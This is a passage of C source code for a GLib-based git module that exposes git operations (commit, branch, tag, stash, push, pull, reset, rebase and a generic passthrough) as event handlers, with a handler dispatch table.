        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_log(PodGitModule *self,
           GVariant     *event_data,
           GVariant     *params,
           GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *repo;
    gint64       count = 20;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        count = pod_params_get_int64(params, "count", 0, count);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: log: no repo_path configured");
        return FALSE;
    }

    args = g_strdup_printf("log --oneline -n %d", (int)count);
    output = run_git_command(repo, args);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: log failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_diff(PodGitModule *self,
            GVariant     *event_data,
            GVariant     *params,
            GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *repo;
    gboolean     staged = FALSE;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        staged = pod_params_get_boolean(params, "staged", 0, staged);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: diff: no repo_path configured");
        return FALSE;
    }

    output = run_git_command(repo, staged ? "diff --staged" : "diff");

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output != NULL ? output : ""));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_add(PodGitModule *self,
           GVariant     *event_data,
           GVariant     *params,
           GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *paths_param = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        paths_param = pod_params_get_string_or(params, "paths", 0, paths_param);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: add: no repo_path configured");
        return FALSE;
    }

    /*
     * The paths are a space-separated list, so they are still lexed, but
     * after "--": a path is never one of git's options.
     */
    args = g_strdup_printf("add -- %s",
                           (paths_param != NULL && paths_param[0] != '\0')
                               ? paths_param : ".");
    output = run_git_command(repo, args);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: add failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_commit(PodGitModule *self,
              GVariant     *event_data,
              GVariant     *params,
              GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *message = NULL;
    gboolean     allow_empty = FALSE;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 2, repo_path_override);
        message = pod_params_get_string_or(params, "message", 0, message);
        allow_empty = pod_params_get_boolean(params, "allow_empty", 1, allow_empty);
    }

    if (message == NULL || message[0] == '\0')
    {
        g_warning("git: commit: 'message' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: commit: no repo_path configured");
        return FALSE;
    }

    if (allow_empty)
        output = run_git_words(repo, 4, "commit", "--allow-empty", "-m",
                               message, NULL);
    else
        output = run_git_words(repo, 3, "commit", "-m", message, NULL);

    if (output == NULL)
    {
        g_warning("git: commit failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_checkout(PodGitModule *self,
                GVariant     *event_data,
                GVariant     *params,
                GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *branch = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        branch = pod_params_get_string_or(params, "branch", 0, branch);
    }

    if (branch == NULL || branch[0] == '\0')
    {
        g_warning("git: checkout: 'branch' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: checkout: no repo_path configured");
        return FALSE;
    }

    args = NULL;
    output = run_git_words(repo, 1, "checkout", branch, NULL);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: checkout failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_create_branch(PodGitModule *self,
                     GVariant     *event_data,
                     GVariant     *params,
                     GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *branch = NULL;
    const gchar *from = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 2, repo_path_override);
        branch = pod_params_get_string_or(params, "branch", 0, branch);
        from = pod_params_get_string_or(params, "from", 1, from);
    }

    if (branch == NULL || branch[0] == '\0')
    {
        g_warning("git: create_branch: 'branch' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: create_branch: no repo_path configured");
        return FALSE;
    }

    if (from != NULL && from[0] != '\0')
        output = run_git_words(repo, 2, "checkout", "-b", branch, from, NULL);
    else
        output = run_git_words(repo, 2, "checkout", "-b", branch, NULL);

    if (output == NULL)
    {
        g_warning("git: create_branch failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_delete_branch(PodGitModule *self,
                     GVariant     *event_data,
                     GVariant     *params,
                     GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *branch = NULL;
    gboolean     force = FALSE;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 2, repo_path_override);
        branch = pod_params_get_string_or(params, "branch", 0, branch);
        force = pod_params_get_boolean(params, "force", 1, force);
    }

    if (branch == NULL || branch[0] == '\0')
    {
        g_warning("git: delete_branch: 'branch' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: delete_branch: no repo_path configured");
        return FALSE;
    }

    args = NULL;
    output = run_git_words(repo, 2, "branch", force ? "-D" : "-d", branch,
                           NULL);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: delete_branch failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_tag(PodGitModule *self,
           GVariant     *event_data,
           GVariant     *params,
           GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *name = NULL;
    const gchar *commit = NULL;
    const gchar *message = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 3, repo_path_override);
        name = pod_params_get_string_or(params, "name", 0, name);
        commit = pod_params_get_string_or(params, "commit", 1, commit);
        message = pod_params_get_string_or(params, "message", 2, message);
    }

    if (name == NULL || name[0] == '\0')
    {
        g_warning("git: tag: 'name' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: tag: no repo_path configured");
        return FALSE;
    }

    if (message != NULL && message[0] != '\0')
    {
        if (commit != NULL && commit[0] != '\0')
            output = run_git_words(repo, 4, "tag", "-a", "-m", message,
                                   name, commit, NULL);
        else
            output = run_git_words(repo, 4, "tag", "-a", "-m", message,
                                   name, NULL);
    }
    else
    {
        if (commit != NULL && commit[0] != '\0')
            output = run_git_words(repo, 1, "tag", name, commit, NULL);
        else
            output = run_git_words(repo, 1, "tag", name, NULL);
    }

    if (output == NULL)
    {
        g_warning("git: tag failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_delete_tag(PodGitModule *self,
                  GVariant     *event_data,
                  GVariant     *params,
                  GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *name = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        name = pod_params_get_string_or(params, "name", 0, name);
    }

    if (name == NULL || name[0] == '\0')
    {
        g_warning("git: delete_tag: 'name' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: delete_tag: no repo_path configured");
        return FALSE;
    }

    args = NULL;
    output = run_git_words(repo, 2, "tag", "-d", name, NULL);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: delete_tag failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_stash(PodGitModule *self,
             GVariant     *event_data,
             GVariant     *params,
             GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *message = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        message = pod_params_get_string_or(params, "message", 0, message);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: stash: no repo_path configured");
        return FALSE;
    }

    if (message != NULL && message[0] != '\0')
        output = run_git_words(repo, 4, "stash", "push", "-m", message, NULL);
    else
        output = run_git_words(repo, 2, "stash", "push", NULL);

    if (output == NULL)
    {
        g_warning("git: stash failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_stash_pop(PodGitModule *self,
                 GVariant     *event_data,
                 GVariant     *params,
                 GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
        repo_path_override = pod_params_get_string_or(params, "repo_path", 0, repo_path_override);

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: stash_pop: no repo_path configured");
        return FALSE;
    }

    output = run_git_command(repo, "stash pop");

    if (output == NULL)
    {
        g_warning("git: stash_pop failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_pull(PodGitModule *self,
            GVariant     *event_data,
            GVariant     *params,
            GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *remote = NULL;
    const gchar *branch = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 2, repo_path_override);
        remote = pod_params_get_string_or(params, "remote", 0, remote);
        branch = pod_params_get_string_or(params, "branch", 1, branch);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: pull: no repo_path configured");
        return FALSE;
    }

    if (remote != NULL && remote[0] != '\0' && branch != NULL && branch[0] != '\0')
        output = run_git_words(repo, 1, "pull", remote, branch, NULL);
    else if (remote != NULL && remote[0] != '\0')
        output = run_git_words(repo, 1, "pull", remote, NULL);
    else
        output = run_git_words(repo, 1, "pull", NULL);

    if (output == NULL)
    {
        g_warning("git: pull failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_push(PodGitModule *self,
            GVariant     *event_data,
            GVariant     *params,
            GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *remote = NULL;
    const gchar *branch = NULL;
    gboolean     force = FALSE;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 3, repo_path_override);
        remote = pod_params_get_string_or(params, "remote", 0, remote);
        branch = pod_params_get_string_or(params, "branch", 1, branch);
        force = pod_params_get_boolean(params, "force", 2, force);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: push: no repo_path configured");
        return FALSE;
    }

    {
        /* The module's own flag first; the remote and branch are values. */
        const gchar *flag = force ? "--force-with-lease" : NULL;
        guint        n_fixed = force ? 2 : 1;

        args = NULL;
        if (remote != NULL && remote[0] != '\0' && branch != NULL && branch[0] != '\0')
            output = force
                ? run_git_words(repo, n_fixed, "push", flag, remote, branch, NULL)
                : run_git_words(repo, n_fixed, "push", remote, branch, NULL);
        else if (remote != NULL && remote[0] != '\0')
            output = force
                ? run_git_words(repo, n_fixed, "push", flag, remote, NULL)
                : run_git_words(repo, n_fixed, "push", remote, NULL);
        else
            output = run_git_words(repo, n_fixed, "push", flag, NULL);
    }
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: push failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_fetch(PodGitModule *self,
             GVariant     *event_data,
             GVariant     *params,
             GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *remote = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        remote = pod_params_get_string_or(params, "remote", 0, remote);
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: fetch: no repo_path configured");
        return FALSE;
    }

    if (remote != NULL && remote[0] != '\0')
        output = run_git_words(repo, 1, "fetch", remote, NULL);
    else
        output = run_git_words(repo, 1, "fetch", NULL);
    args = NULL;
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: fetch failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_merge(PodGitModule *self,
             GVariant     *event_data,
             GVariant     *params,
             GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *branch = NULL;
    gboolean     no_ff = FALSE;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 2, repo_path_override);
        branch = pod_params_get_string_or(params, "branch", 0, branch);
        no_ff = pod_params_get_boolean(params, "no_ff", 1, no_ff);
    }

    if (branch == NULL || branch[0] == '\0')
    {
        g_warning("git: merge: 'branch' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: merge: no repo_path configured");
        return FALSE;
    }

    if (no_ff)
        output = run_git_words(repo, 2, "merge", "--no-ff", branch, NULL);
    else
        output = run_git_words(repo, 1, "merge", branch, NULL);

    if (output == NULL)
    {
        g_warning("git: merge failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_rebase(PodGitModule *self,
              GVariant     *event_data,
              GVariant     *params,
              GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *onto = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        onto = pod_params_get_string_or(params, "onto", 0, onto);
    }

    if (onto == NULL || onto[0] == '\0')
    {
        g_warning("git: rebase: 'onto' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: rebase: no repo_path configured");
        return FALSE;
    }

    args = NULL;
    output = run_git_words(repo, 1, "rebase", onto, NULL);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: rebase failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_reset(PodGitModule *self,
             GVariant     *event_data,
             GVariant     *params,
             GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *ref = NULL;
    const gchar *mode = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 2, repo_path_override);
        ref = pod_params_get_string_or(params, "ref", 0, ref);
        mode = pod_params_get_string_or(params, "mode", 1, mode);
    }

    if (ref == NULL || ref[0] == '\0')
    {
        g_warning("git: reset: 'ref' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: reset: no repo_path configured");
        return FALSE;
    }

    /*
     * The mode is one of git's own flags by design, so it is checked
     * against the five reset has rather than passed through: anything
     * else would be an option of the caller's choosing.
     */
    {
        static const gchar *const modes[] = {
            "--soft", "--mixed", "--hard", "--merge", "--keep", NULL
        };
        const gchar *flag = (mode != NULL && mode[0] != '\0') ? mode : "--mixed";

        args = NULL;
        if (!g_strv_contains(modes, flag))
        {
            g_warning("git: reset: refused mode '%s'", flag);
            output = NULL;
        }
        else
            output = run_git_words(repo, 2, "reset", flag, ref, NULL);
    }
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: reset failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_cherry_pick(PodGitModule *self,
                   GVariant     *event_data,
                   GVariant     *params,
                   GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *hash = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        hash = pod_params_get_string_or(params, "hash", 0, hash);
    }

    if (hash == NULL || hash[0] == '\0')
    {
        g_warning("git: cherry_pick: 'hash' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: cherry_pick: no repo_path configured");
        return FALSE;
    }

    args = NULL;
    output = run_git_words(repo, 1, "cherry-pick", hash, NULL);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: cherry_pick failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_revert(PodGitModule *self,
              GVariant     *event_data,
              GVariant     *params,
              GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *hash = NULL;
    const gchar *repo;
    gchar       *args;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        hash = pod_params_get_string_or(params, "hash", 0, hash);
    }

    if (hash == NULL || hash[0] == '\0')
    {
        g_warning("git: revert: 'hash' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: revert: no repo_path configured");
        return FALSE;
    }

    args = NULL;
    output = run_git_words(repo, 2, "revert", "--no-edit", hash, NULL);
    g_free(args);

    if (output == NULL)
    {
        g_warning("git: revert failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

static gboolean
handle_run(PodGitModule *self,
           GVariant     *event_data,
           GVariant     *params,
           GVariant    **result)
{
    const gchar *repo_path_override = NULL;
    const gchar *args_param = NULL;
    const gchar *repo;
    gchar       *output;

    (void)event_data;

    if (params != NULL)
    {
        repo_path_override = pod_params_get_string_or(params, "repo_path", 1, repo_path_override);
        args_param = pod_params_get_string_or(params, "args", 0, args_param);
    }

    if (args_param == NULL || args_param[0] == '\0')
    {
        g_warning("git: run: 'args' param is required");
        return FALSE;
    }

    repo = (repo_path_override != NULL && repo_path_override[0] != '\0')
           ? repo_path_override : self->repo_path;

    if (repo == NULL)
    {
        g_warning("git: run: no repo_path configured");
        return FALSE;
    }

    output = run_git_command(repo, args_param);

    if (output == NULL)
    {
        g_warning("git: run failed");
        return FALSE;
    }

    if (result != NULL)
    {
        GVariantBuilder rb;
        g_variant_builder_init(&rb, G_VARIANT_TYPE("a{sv}"));
        g_variant_builder_add(&rb, "{sv}", "success",
                              g_variant_new_boolean(TRUE));
        g_variant_builder_add(&rb, "{sv}", "output",
                              pod_variant_new_string_lossy(output));
        *result = g_variant_builder_end(&rb);
    }

    g_free(output);
    return TRUE;
}

/* ------------------------------------------------------------------ */
/* PodEventHandler dispatch                                           */
/* ------------------------------------------------------------------ */

static gboolean
pod_git_module_handle_event(PodEventHandler  *handler,
                            const gchar      *event_name,
                            GVariant         *event_data,
                            GVariant         *params,
                            GVariant        **result)
{
    PodGitModule *self = POD_GIT_MODULE(handler);

    if (g_strcmp0(event_name, "status") == 0)
        return handle_status(self, event_data, params, result);
    if (g_strcmp0(event_name, "log") == 0)
        return handle_log(self, event_data, params, result);
    if (g_strcmp0(event_name, "diff") == 0)
        return handle_diff(self, event_data, params, result);
    if (g_strcmp0(event_name, "add") == 0)
        return handle_add(self, event_data, params, result);
    if (g_strcmp0(event_name, "commit") == 0)
        return handle_commit(self, event_data, params, result);
    if (g_strcmp0(event_name, "checkout") == 0)
        return handle_checkout(self, event_data, params, result);
    if (g_strcmp0(event_name, "create_branch") == 0)
        return handle_create_branch(self, event_data, params, result);
    if (g_strcmp0(event_name, "delete_branch") == 0)
        return handle_delete_branch(self, event_data, params, result);
    if (g_strcmp0(event_name, "tag") == 0)
        return handle_tag(self, event_data, params, result);
    if (g_strcmp0(event_name, "delete_tag") == 0)
        return handle_delete_tag(self, event_data, params, result);
    if (g_strcmp0(event_name, "stash") == 0)
        return handle_stash(self, event_data, params, result);
    if (g_strcmp0(event_name, "stash_pop") == 0)
        return handle_stash_pop(self, event_data, params, result);
    if (g_strcmp0(event_name, "pull") == 0)
        return handle_pull(self, event_data, params, result);
    if (g_strcmp0(event_name, "push") == 0)
        return handle_push(self, event_data, params, result);
    if (g_strcmp0(event_name, "fetch") == 0)
        return handle_fetch(self, event_data, params, result);
    if (g_strcmp0(event_name, "merge") == 0)
        return handle_merge(self, event_data, params, result);
    if (g_strcmp0(event_name, "rebase") == 0)
        return handle_rebase(self, event_data, params, result);
    if (g_strcmp0(event_name, "reset") == 0)
        return handle_reset(self, event_data, params, result);
    if (g_strcmp0(event_name, "cherry_pick") == 0)
        return handle_cherry_pick(self, event_data, params, result);
    if (g_strcmp0(event_name, "revert") == 0)
        return handle_revert(self, event_data, params, result);
    if (g_strcmp0(event_name, "run") == 0)
        return handle_run(self, event_data, params, result);

    g_warning("git: unknown handler '%s'", event_name);
    return FALSE;
}

static const gchar *const *
pod_git_module_get_supported_handlers(PodEventHandler *handler)
{
    (void)handler;
    return handler_events;
}

static const PodHandlerParamInfo *
pod_git_module_get_handler_params(PodEventHandler *handler,
                                  const gchar     *handler_name,
                                  guint           *n_params)
{
    /* repo_path appears in every handler as an optional override */
    static const PodHandlerParamInfo status_params[] = {
        { "repo_path", "string", "Override the instance repo path", FALSE }
    };
    static const PodHandlerParamInfo log_params[] = {
        { "count",     "integer", "Number of commits to show (default 20)", FALSE },
        { "repo_path", "string",  "Override the instance repo path",        FALSE }
    };
    static const PodHandlerParamInfo diff_params[] = {
        { "staged",    "boolean", "Show staged diff instead of working tree", FALSE },
